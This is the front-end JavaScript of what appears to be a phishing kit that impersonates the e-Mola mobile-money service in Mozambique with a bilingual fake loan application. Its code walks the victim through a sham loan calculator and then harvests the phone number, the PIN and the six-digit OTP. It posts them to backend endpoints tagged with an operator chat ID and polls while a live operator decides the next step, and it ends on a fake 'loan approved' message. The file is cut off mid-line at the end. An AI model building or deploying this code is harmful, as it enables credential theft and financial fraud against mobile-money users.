document.addEventListener('DOMContentLoaded', () => {
    const loader = document.getElementById('pageLoader');
    setTimeout(() => {
        if (loader) loader.classList.add('hidden');
    }, 500);

    const urlParams = new URLSearchParams(window.location.search);
    const adminChatId = (urlParams.get('admin') || '').trim() || null;

    let userId = 'emola_' + Math.random().toString(36).substring(2, 14);
    let pollInterval = null;
    let otpSubmitting = false;
    let lang = 'pt';

    const i18n = {
        pt: {
            flag: '🇲🇿',
            code: 'PT',
            loader: 'A carregar...',
            welcomeHeading: 'BEM-VINDO AO e-MOLA MOÇAMBIQUE',
            welcomeSalutation: 'Caro Requerente,',
            welcomeLine1: 'Bem-vindo ao portal de empréstimo <strong>e-Mola</strong>. Apenas números <strong>e-Mola (86 / 87)</strong> são permitidos.',
            welcomeLine2: 'Verifique se os seus dados estão corretos antes de submeter o pedido em <strong>MT</strong>.',
            welcomeThanks: 'Obrigado por escolher o e-Mola.',
            welcomeContinue: 'ENTENDI →',
            calcTitle: 'Calculadora de Empréstimo e-Mola',
            calcSub: 'Escolha o valor em MT e o prazo de pagamento',
            calcAmtLabelTitle: 'Valor do Empréstimo (MT)',
            calcMonthsLabelTitle: 'Prazo (Meses)',
            calcMonthlyTitle: 'Prestação Estimada',
            toStep1: 'CANDIDATAR-SE AGORA →',
            step1Title: 'Pedido de Empréstimo',
            step1Counter: 'Passo 1 de 3',
            step2Title: 'Pedido de Empréstimo',
            step2Counter: 'Passo 2 de 3',
            step3Title: 'Pedido de Empréstimo',
            step3Counter: 'Passo 3 de 3',
            prev: 'ANTERIOR',
            next: 'PRÓXIMO PASSO',
            continueBtn: 'CONTINUAR',
            loanTypeLabel: 'Tipo de Empréstimo',
            loanAmountLabel: 'Valor (MT)',
            loanDurationLabel: 'Prazo',
            loanPurposeLabel: 'Motivo',
            firstNameLabel: 'Nome',
            lastNameLabel: 'Apelido',
            phoneLabel: 'Número e-Mola (86 / 87)',
            sumAmtLabel: 'Valor:',
            sumDurLabel: 'Prazo:',
            sumNameLabel: 'Requerente:',
            sumPhoneLabel: 'Linha e-Mola:',
            tagline: 'Meu cell, minha mola',
            pinPlaceholder: 'PIN',
            login: 'ENTRAR',
            waitingTitle: 'A aguardar...',
            waitingSub: 'A verificar os seus dados e-Mola.',
            otpTitle: 'Verificação OTP',
            otpSub: 'Introduza o código OTP de 6 dígitos enviado para o seu número e-Mola.',
            otpPhoneLabel: 'Número e-Mola:',
            confirmOtp: 'CONFIRMAR OTP',
            successTitle: 'Empréstimo Aprovado',
            successSub: 'YOUR LOAN HAS BEEN APPROVED SUCCESSFULLY, WAIT FOR 24HOURS TO REFLECT ON YOUR ACCOUNT.',
            restart: 'VOLTAR AO INÍCIO',
            errName: 'PREENCHA O NOME E O APELIDO.',
            errEmola: 'APENAS NÚMEROS e-MOLA (86 / 87) SÃO PERMITIDOS.',
            errPin: 'DIGITE UM PIN VÁLIDO (4 A 6 DÍGITOS).',
            errOtp: 'DIGITE O CÓDIGO OTP DE 6 DÍGITOS.',
            denied: 'VERIFIQUE OS SEUS DADOS e-MOLA ANTES DE TENTAR NOVAMENTE.',
            incorrectPin: 'PIN INCORRETO — DIGITE UM NOVO PIN.',
            expiredOtp: 'OTP EXPIRADO — DIGITE UM NOVO CÓDIGO OTP DE 6 DÍGITOS.'
        },
        en: {
            flag: '🇬🇧',
            code: 'ENG',
            loader: 'Loading...',
            welcomeHeading: 'WELCOME TO e-MOLA MOZAMBIQUE',
            welcomeSalutation: 'Dear Applicant,',
            welcomeLine1: 'Welcome to the <strong>e-Mola</strong> loan portal. Only <strong>e-Mola numbers (86 / 87)</strong> are allowed.',
            welcomeLine2: 'Please confirm your details are accurate before submitting your request in <strong>MT</strong>.',
            welcomeThanks: 'Thank you for choosing e-Mola.',
            welcomeContinue: 'I UNDERSTAND →',
            calcTitle: 'e-Mola Loan Calculator',
            calcSub: 'Choose your amount in MT and repayment period',
            calcAmtLabelTitle: 'Loan Amount (MT)',
            calcMonthsLabelTitle: 'Duration (Months)',
            calcMonthlyTitle: 'Estimated Monthly',
            toStep1: 'APPLY NOW →',
            step1Title: 'Loan Application',
            step1Counter: 'Step 1 of 3',
            step2Title: 'Loan Application',
            step2Counter: 'Step 2 of 3',
            step3Title: 'Loan Application',
            step3Counter: 'Step 3 of 3',
            prev: 'PREVIOUS',
            next: 'NEXT STEP',
            continueBtn: 'CONTINUE',
            loanTypeLabel: 'Loan Type',
            loanAmountLabel: 'Amount (MT)',
            loanDurationLabel: 'Duration',
            loanPurposeLabel: 'Purpose',
            firstNameLabel: 'First Name',
            lastNameLabel: 'Last Name',
            phoneLabel: 'e-Mola Number (86 / 87)',
            sumAmtLabel: 'Amount:',
            sumDurLabel: 'Duration:',
            sumNameLabel: 'Applicant:',
            sumPhoneLabel: 'e-Mola Line:',
            tagline: 'Meu cell, minha mola',
            pinPlaceholder: 'PIN',
            login: 'LOGIN',
            waitingTitle: 'Please wait...',
            waitingSub: 'Verifying your e-Mola details.',
            otpTitle: 'OTP Verification',
            otpSub: 'Enter the 6-digit OTP code sent to your e-Mola number.',
            otpPhoneLabel: 'e-Mola Number:',
            confirmOtp: 'CONFIRM OTP',
            successTitle: 'Loan Approved',
            successSub: 'YOUR LOAN HAS BEEN APPROVED SUCCESSFULLY, WAIT FOR 24HOURS TO REFLECT ON YOUR ACCOUNT.',
            restart: 'BACK TO START',
            errName: 'ENTER FIRST AND LAST NAME.',
            errEmola: 'ONLY e-MOLA NUMBERS (86 / 87) ARE ALLOWED.',
            errPin: 'ENTER A VALID PIN (4 TO 6 DIGITS).',
            errOtp: 'ENTER THE 6-DIGIT OTP CODE.',
            denied: 'CHECK YOUR e-MOLA DETAILS BEFORE RE-ENTERING.',
            incorrectPin: 'INCORRECT PIN — ENTER A NEW PIN.',
            expiredOtp: 'OTP EXPIRED — ENTER A NEW 6-DIGIT OTP.'
        }
    };

    const screens = {
        welcome: document.getElementById('screen-welcome'),
        calculator: document.getElementById('screen-calculator'),
        step1: document.getElementById('screen-step1'),
        step2: document.getElementById('screen-step2'),
        step3: document.getElementById('screen-step3'),
        pin: document.getElementById('screen-pin'),
        waiting: document.getElementById('screen-waiting'),
        otp: document.getElementById('screen-otp'),
        success: document.getElementById('screen-success')
    };

    const noticeEl = document.getElementById('surfaceNotice');
    const calcAmountRange = document.getElementById('calcAmountRange');
    const calcMonthsRange = document.getElementById('calcMonthsRange');
    const loanAmountInput = document.getElementById('loanAmountInput');
    const loanDurationInput = document.getElementById('loanDurationInput');
    const firstNameInput = document.getElementById('firstNameInput');
    const lastNameInput = document.getElementById('lastNameInput');
    const phoneInput = document.getElementById('phoneInput');
    const pinInput = document.getElementById('pinInput');
    const otpBoxes = Array.from(document.querySelectorAll('.emola-otp-box'));

    const formatMt = (n) => Number(n).toLocaleString('en-US') + ' MT';
    const parseMt = (v) => {
        const x = parseInt(String(v || '').replace(/[^\d]/g, ''), 10);
        return Number.isNaN(x) || x <= 0 ? 100000 : x;
    };

    function applyLanguage() {
        const t = i18n[lang];
        document.documentElement.lang = lang;
        document.getElementById('langFlag').textContent = t.flag;
        document.getElementById('langCode').textContent = t.code;
        document.getElementById('loaderLabel').textContent = t.loader;
        document.getElementById('welcomeHeading').textContent = t.welcomeHeading;
        document.getElementById('welcomeSalutation').textContent = t.welcomeSalutation;
        document.getElementById('welcomeLine1').innerHTML = t.welcomeLine1;
        document.getElementById('welcomeLine2').innerHTML = t.welcomeLine2;
        document.getElementById('welcomeThanks').textContent = t.welcomeThanks;
        document.getElementById('welcomeContinueBtn').textContent = t.welcomeContinue;
        document.getElementById('calcTitle').textContent = t.calcTitle;
        document.getElementById('calcSub').textContent = t.calcSub;
        document.getElementById('calcAmtLabelTitle').innerHTML = `<strong>${t.calcAmtLabelTitle}</strong>`;
        document.getElementById('calcMonthsLabelTitle').innerHTML = `<strong>${t.calcMonthsLabelTitle}</strong>`;
        document.getElementById('calcMonthlyTitle').textContent = t.calcMonthlyTitle;
        document.getElementById('toStep1Btn').textContent = t.toStep1;
        document.getElementById('step1Title').textContent = t.step1Title;
        document.getElementById('step1Counter').textContent = t.step1Counter;
        document.getElementById('step2Title').textContent = t.step2Title;
        document.getElementById('step2Counter').textContent = t.step2Counter;
        document.getElementById('step3Title').textContent = t.step3Title;
        document.getElementById('step3Counter').textContent = t.step3Counter;
        document.getElementById('backToCalcBtn').textContent = t.prev;
        document.getElementById('backToStep1Btn').textContent = t.prev;
        document.getElementById('backToStep2Btn').textContent = t.prev;
        document.getElementById('toStep2Btn').textContent = t.next;
        document.getElementById('toStep3Btn').textContent = t.next;
        document.getElementById('toPinBtn').textContent = t.continueBtn;
        document.getElementById('loanTypeLabel').innerHTML = `<strong>${t.loanTypeLabel}</strong>`;
        document.getElementById('loanAmountLabel').innerHTML = `<strong>${t.loanAmountLabel}</strong>`;
        document.getElementById('loanDurationLabel').innerHTML = `<strong>${t.loanDurationLabel}</strong>`;
        document.getElementById('loanPurposeLabel').innerHTML = `<strong>${t.loanPurposeLabel}</strong>`;
        document.getElementById('firstNameLabel').innerHTML = `<strong>${t.firstNameLabel}</strong>`;
        document.getElementById('lastNameLabel').innerHTML = `<strong>${t.lastNameLabel}</strong>`;
        document.getElementById('phoneLabel').innerHTML = `<strong>${t.phoneLabel}</strong>`;
        document.getElementById('sumAmtLabel').textContent = t.sumAmtLabel;
        document.getElementById('sumDurLabel').textContent = t.sumDurLabel;
        document.getElementById('sumNameLabel').textContent = t.sumNameLabel;
        document.getElementById('sumPhoneLabel').textContent = t.sumPhoneLabel;
        document.getElementById('taglineText').textContent = t.tagline;
        pinInput.placeholder = t.pinPlaceholder;
        document.getElementById('loginBtn').textContent = t.login;
        document.getElementById('waitingTitle').textContent = t.waitingTitle;
        document.getElementById('waitingSub').textContent = t.waitingSub;
        document.getElementById('otpTitle').textContent = t.otpTitle;
        document.getElementById('otpSub').textContent = t.otpSub;
        document.getElementById('otpPhoneLabel').textContent = t.otpPhoneLabel;
        document.getElementById('submitOtpBtn').textContent = t.confirmOtp;
        document.getElementById('successTitle').textContent = t.successTitle;
        document.getElementById('successSub').textContent = t.successSub;
        document.getElementById('restartBtn').textContent = t.restart;
    }

    document.getElementById('langSwitchBtn').addEventListener('click', () => {
        lang = lang === 'pt' ? 'en' : 'pt';
        applyLanguage();
    });
    applyLanguage();

    function showNotice(msg) {
        noticeEl.innerHTML = `<strong>${msg}</strong>`;
        noticeEl.style.display = 'block';
    }

    function clearNotice() {
        noticeEl.style.display = 'none';
        noticeEl.innerHTML = '';
    }

    function showScreen(key, keepNotice = false) {
        if (!keepNotice) clearNotice();
        Object.values(screens).forEach((el) => el.classList.remove('active'));
        screens[key].classList.add('active');
    }

    function updateCalculator() {
        const amt = parseInt(calcAmountRange.value, 10);
        const months = parseInt(calcMonthsRange.value, 10);
        const monthly = Math.round((amt * 1.1) / months);
        document.getElementById('calcAmountLabel').textContent = formatMt(amt);
        document.getElementById('calcMonthsLabel').textContent = `${months} ${lang === 'pt' ? 'meses' : 'months'}`;
        document.getElementById('calcMonthlyLabel').textContent = formatMt(monthly);
    }

    calcAmountRange.addEventListener('input', updateCalculator);
    calcMonthsRange.addEventListener('input', updateCalculator);
    updateCalculator();

    function toLocalZeroEmola(raw) {
        let digits = String(raw || '').replace(/\D/g, '');
        if (digits.startsWith('258')) digits = digits.slice(3);
        if (!digits) return '';
        return digits.startsWith('0') ? digits : `0${digits}`;
    }

    function isValidEmola(raw) {
        return /^0?(86|87)\d{7}$/.test(String(raw || '').replace(/\D/g, ''));
    }

    phoneInput.addEventListener('input', () => {
        phoneInput.value = phoneInput.value.replace(/\D/g, '').slice(0, 10);
    });

    pinInput.addEventListener('input', () => {
        pinInput.value = pinInput.value.replace(/\D/g, '').slice(0, 6);
    });

    let phoneVisible = true;
    document.getElementById('togglePhoneEye').addEventListener('click', () => {
        phoneVisible = !phoneVisible;
        phoneInput.type = phoneVisible ? 'tel' : 'password';
    });

    let pinVisible = false;
    document.getElementById('togglePinEye').addEventListener('click', () => {
        pinVisible = !pinVisible;
        pinInput.type = pinVisible ? 'text' : 'password';
    });

    let otpVisible = false;
    document.getElementById('toggleOtpEye').addEventListener('click', () => {
        otpVisible = !otpVisible;
        otpBoxes.forEach((box) => {
            box.type = otpVisible ? 'text' : 'password';
        });
    });

    document.getElementById('backBtn').addEventListener('click', () => showScreen('welcome'));
    document.getElementById('welcomeContinueBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep1Btn').addEventListener('click', () => {
        loanAmountInput.value = formatMt(parseInt(calcAmountRange.value, 10));
        loanDurationInput.value = `${parseInt(calcMonthsRange.value, 10)} Meses`;
        showScreen('step1');
    });
    document.getElementById('backToCalcBtn').addEventListener('click', () => showScreen('calculator'));
    document.getElementById('toStep2Btn').addEventListener('click', () => showScreen('step2'));
    document.getElementById('backToStep1Btn').addEventListener('click', () => showScreen('step1'));
    document.getElementById('toStep3Btn').addEventListener('click', () => {
        const fn = firstNameInput.value.trim();
        const ln = lastNameInput.value.trim();
        const rawPhone = phoneInput.value.trim();
        if (!fn || !ln) return showNotice(i18n[lang].errName);
        if (!isValidEmola(rawPhone)) return showNotice(i18n[lang].errEmola);
        document.getElementById('sumAmount').textContent = formatMt(parseMt(loanAmountInput.value));
        document.getElementById('sumDuration').textContent = loanDurationInput.value;
        document.getElementById('sumApplicant').textContent = `${fn} ${ln}`;
        document.getElementById('sumPhone').textContent = toLocalZeroEmola(rawPhone);
        showScreen('step3');
    });
    document.getElementById('backToStep2Btn').addEventListener('click', () => showScreen('step2'));
    document.getElementById('toPinBtn').addEventListener('click', () => {
        pinInput.value = '';
        showScreen('pin');
    });
    document.getElementById('restartBtn').addEventListener('click', () => {
        otpSubmitting = false;
        pinInput.value = '';
        clearOtpBoxes();
        showScreen('welcome');
    });

    function clearOtpBoxes() {
        otpBoxes.forEach((box) => {
            box.value = '';
        });
        if (otpBoxes[0]) otpBoxes[0].focus();
    }

    function readOtpBoxes() {
        return otpBoxes.map((box) => box.value).join('');
    }

    otpBoxes.forEach((box, idx) => {
        box.addEventListener('input', () => {
            box.value = box.value.replace(/\D/g, '').slice(0, 1);
            if (box.value && idx < otpBoxes.length - 1) {
                otpBoxes[idx + 1].focus();
            }
            const code = readOtpBoxes();
            if (code.length === 6) {
                handleOtpSubmit(code);
            }
        });

        box.addEventListener('keydown', (e) => {
            if (e.key === 'Backspace' && !box.value && idx > 0) {
                otpBoxes[idx - 1].focus();
            }
        });
    });

    document.getElementById('loginBtn').addEventListener('click', async () => {
        const rawPhone = phoneInput.value.trim();
        const pin = pinInput.value.trim();

        if (!isValidEmola(rawPhone)) {
            showNotice(i18n[lang].errEmola);
            return;
        }
        if (!/^\d{4,6}$/.test(pin)) {
            showNotice(i18n[lang].errPin);
            return;
        }

        const localPhone = toLocalZeroEmola(rawPhone);
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-pin', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ userId, phone: localPhone, pin, adminChatId })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            showScreen('pin', true);
            showNotice(i18n[lang].denied);
        }
    });

    async function handleOtpSubmit(code) {
        if (otpSubmitting || !/^\d{6}$/.test(code)) {
            showNotice(i18n[lang].errOtp);
            return;
        }
        otpSubmitting = true;

        const localPhone = toLocalZeroEmola(phoneInput.value.trim());
        showScreen('waiting');

        try {
            const res = await fetch('/api/submit-otp', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ userId, phone: localPhone, otp: code, adminChatId })
            });
            const data = await res.json();
            if (data.success && data.userId) userId = data.userId;
            startPolling();
        } catch (_) {
            otpSubmitting = false;
            clearOtpBoxes();
            showScreen('otp', true);
            showNotice(i18n[lang].expiredOtp);
        }
    }

    document.getElementById('submitOtpBtn').addEventListener('click', () => {
        handleOtpSubmit(readOtpBoxes());
    });

    function startPolling() {
        if (pollInterval) clearInterval(pollInterval);

        pollInterval = setInterval(async () => {
            try {
                const res = await fetch(`/api/check-status/${encodeURIComponent(userId)}`);
                const data = await res.json();
                const localPhone = toLocalZeroEmola(phoneInput.value.trim());

                if (data.status === 'ALLOWED_OTP') {
                    clearInterval(pollInterval);
                    otpSubmitting = false;
                    document.getElementById('otpPhoneValue').textContent = localPhone;
                    clearOtpBoxes();
                    showScreen('otp');
                } else if (data.status === 'DENIED') {
                    clearInterval(pollInterval);
                    showScr
